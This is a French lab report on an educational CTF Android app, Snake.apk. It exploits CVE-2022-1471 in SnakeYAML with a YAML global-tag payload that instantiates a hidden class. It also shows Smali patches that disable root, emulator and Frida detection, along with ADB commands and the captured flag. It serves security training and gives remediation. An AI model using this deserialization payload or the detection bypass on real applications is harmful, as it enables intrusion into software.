# Rapport de Lab — Snake.apk (CVE-2022-1471 / SnakeYAML)

## Informations générales

| Champ | Valeur |
|---|---|
| Date | 07/06/2025 |
| Application | Snake.apk |
| Package | com.pwnsec.snake |
| Outils | JADX-GUI · apktool · apksigner · ADB · logcat |
| Périmètre | APK CTF pédagogique — émulateur API 28 isolé |

---

## Résumé du challenge

L'application implémente des protections anti-root, anti-émulateur et anti-Frida via la librairie native. Elle parse un fichier YAML avec SnakeYAML 1.33 (vulnérable à CVE-2022-1471). L'objectif est d'exploiter la désérialisation unsafe pour instancier la classe cachée `BigBoss` et récupérer le flag dans logcat.

---

## Flux d'exploitation

```
Intent (SNAKE=BigBoss)
  → MainActivity lit /sdcard/Snake/Skull_Face.yml
  → SnakeYAML parse le payload
  → Instanciation de BigBoss("Snaaaaaaaaaaaaaake")
  → Appel JNI stringFromJNI()
  → Flag affiché dans logcat
```

---

## Étapes réalisées

**Étape 1 — Analyse statique (JADX-GUI)**
- `MainActivity` vérifie l'extra Intent `SNAKE == "BigBoss"` avant toute action.
- Si validé → lecture de `/sdcard/Snake/Skull_Face.yml` et parsing SnakeYAML.
- Classe `BigBoss` : charge une lib native, appelle `stringFromJNI()` si paramètre == `"Snaaaaaaaaaaaaaake"`.
- Protections détectées : `Build.TAGS`, fichiers `su`, `ro.hardware`, scan Frida dans la lib native.

**Étape 2 — Patch Smali (bypass anti-root / anti-émulateur / anti-Frida)**
```bash
apktool d snake.apk -o snake_smali
```
- Méthodes de détection localisées via JADX (strings : `"root"`, `"su"`, `"emulator"`, `"frida"`).
- Patch appliqué : retour forcé à `false` dans chaque méthode de détection :
```smali
const/4 v0, 0x0
return v0
```
```bash
apktool b snake_smali -o snake_patched.apk
apksigner sign --ks ton_keystore.jks snake_patched.apk
adb install -r snake_patched.apk
```

**Étape 3 — Création du payload YAML**
```bash
adb shell mkdir -p /sdcard/Snake
```
Contenu de `Skull_Face.yml` :
```yaml
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```
- `!!com.pwnsec.snake.BigBoss` : tag global YAML → instanciation arbitraire (CVE-2022-1471).
- `["Snaaaaaaaaaaaaaake"]` : paramètre exact attendu par `BigBoss`.
```bash
adb push Skull_Face.yml /sdcard/Snake/Skull_Face.yml
```

**Étape 4 — Lancement via Intent ADB**
```bash
adb shell am start -n com.pwnsec.snake/.MainActivity -e SNAKE BigBoss
```

**Étape 5 — Récupération du flag**
```bash
adb logcat | grep -i "PWNSEC"
```

---

## Flag

```
PWNSEC{W3'r3_N0t_T00l5_0f_The_g0v3rnm3n7_0R_4ny0n3_3ls3}
```

---

## Analyse de la vulnérabilité (CVE-2022-1471)

- **Composant** : SnakeYAML ≤ 1.33
- **Type** : Désérialisation unsafe — instanciation arbitraire de classes Java via global tags `!!`
- **Impact** : Exécution de code arbitraire au parsing d'un fichier YAML contrôlé par l'attaquant
- **Remédiation** : Migrer vers SnakeYAML ≥ 2.0 ou utiliser `SafeConstructor` pour bloquer les global tags

---

## Clôture

- Analyse réalisée sur émulateur propre API 28 — aucune donnée réelle manipulée.
- APK CTF pédagogique — cadre de formation autorisé.
